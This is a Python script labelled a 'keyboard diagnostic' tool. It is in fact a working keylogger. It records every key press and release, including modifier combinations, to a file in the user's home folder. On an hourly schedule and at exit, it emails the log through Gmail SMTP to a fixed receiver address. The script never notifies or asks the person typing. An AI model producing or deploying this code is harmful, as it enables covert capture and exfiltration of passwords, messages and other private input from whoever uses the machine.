
import os
import time
from datetime import datetime, timedelta
from pynput import keyboard
import threading
import smtplib
from email.message import EmailMessage

# ---------------- Configuration ----------------
home_dir = os.path.expanduser("~")
log_dir = os.path.join(home_dir, "KeyboardDiagnostics")
os.makedirs(log_dir, exist_ok=True)

log_file = os.path.join(log_dir, "keyboard_diagnostic_log.txt")
max_log_size = 5 * 1024 * 1024  # 5 MB

# Email configuration
sender_email = "yourcompany@gmail.com"
receiver_email = "reports@company.com"
email_password = "YOUR_APP_PASSWORD"  # Use Gmail App Password
email_subject = "Keyboard Diagnostic Log"
email_body = "Attached is the keyboard diagnostic log from the session."

# Session settings
session_duration_minutes = 5   # Each session duration
session_interval_minutes = 60  # Time between sessions

# ---------------- Globals ----------------
log_data = []
keys_pressed = set()
stop_flag = threading.Event()

# ---------------- Helper Functions ----------------
def get_timestamp():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]

def rotate_log():
    if os.path.exists(log_file) and os.path.getsize(log_file) > max_log_size:
        backup_file = log_file.replace(".txt", f"_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
        os.rename(log_file, backup_file)

def format_modifiers(keys_pressed):
    mods = []
    if keyboard.Key.ctrl_l in keys_pressed or keyboard.Key.ctrl_r in keys_pressed:
        mods.append("Ctrl")
    if keyboard.Key.alt_l in keys_pressed or keyboard.Key.alt_r in keys_pressed:
        mods.append("Alt")
    if keyboard.Key.shift in keys_pressed:
        mods.append("Shift")
    if keyboard.Key.cmd in keys_pressed:
        mods.append("Meta")
    return "+".join(mods) + "+" if mods else ""

def save_log():
    if log_data:
        with open(log_file, "a") as f:
            f.write("\n".join(log_data) + "\n")
        log_data.clear()

def send_log_email():
    if not os.path.exists(log_file):
        return
    try:
        msg = EmailMessage()
        msg['From'] = sender_email
        msg['To'] = receiver_email
        msg['Subject'] = email_subject
        msg.set_content(email_body)

        with open(log_file, "rb") as f:
            file_data = f.read()
            file_name = os.path.basename(log_file)
        msg.add_attachment(file_data, maintype="text", subtype="plain", filename=file_name)

        with smtplib.SMTP_SSL('smtp.gmail.com', 465) as server:
            server.login(sender_email, email_password)
            server.send_message(msg)
        print(f"Log emailed successfully to {receiver_email}")
    except Exception as e:
        print(f"Error sending email: {e}")

# ---------------- Listener Callbacks ----------------
def on_press(key):
    keys_pressed.add(key)
    timestamp = get_timestamp()
    mods = format_modifiers(keys_pressed)
    try:
        key_name = key.char
    except AttributeError:
        key_name = f"[{key.name}]"
    log_data.append(f"{timestamp} | DOWN | {mods}{key_name} | Code: {key}")

def on_release(key):
    keys_pressed.discard(key)
    timestamp = get_timestamp()
    mods = format_modifiers(keys_pressed)
    try:
        key_name = key.char
    except AttributeError:
        key_name = f"[{key.name}]"
    log_data.append(f"{timestamp} | UP   | {mods}{key_name} | Code: {key}")

# ---------------- Session Runner ----------------
def run_session(duration_minutes):
    rotate_log()
    end_time = datetime.now() + timedelta(minutes=duration_minutes)
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        while datetime.now() < end_time and not stop_flag.is_set():
            time.sleep(0.1)
        listener.stop()
    save_log()
    send_log_email()

# ---------------- Scheduler ----------------
def run_scheduler():
    while not stop_flag.is_set():
        run_session(session_duration_minutes)
        # Wait until next session
        for _ in range(session_interval_minutes*60):
            if stop_flag.is_set():
                break
            time.sleep(1)

# ---------------- Main ----------------
if __name__ == "__main__":
    threading.Thread(target=run_scheduler, daemon=True).start()
    try:
        while threading.active_count() > 0:
            time.sleep(1)
    except KeyboardInterrupt:
        stop_flag.set()
        save_log()
        send_log_email()

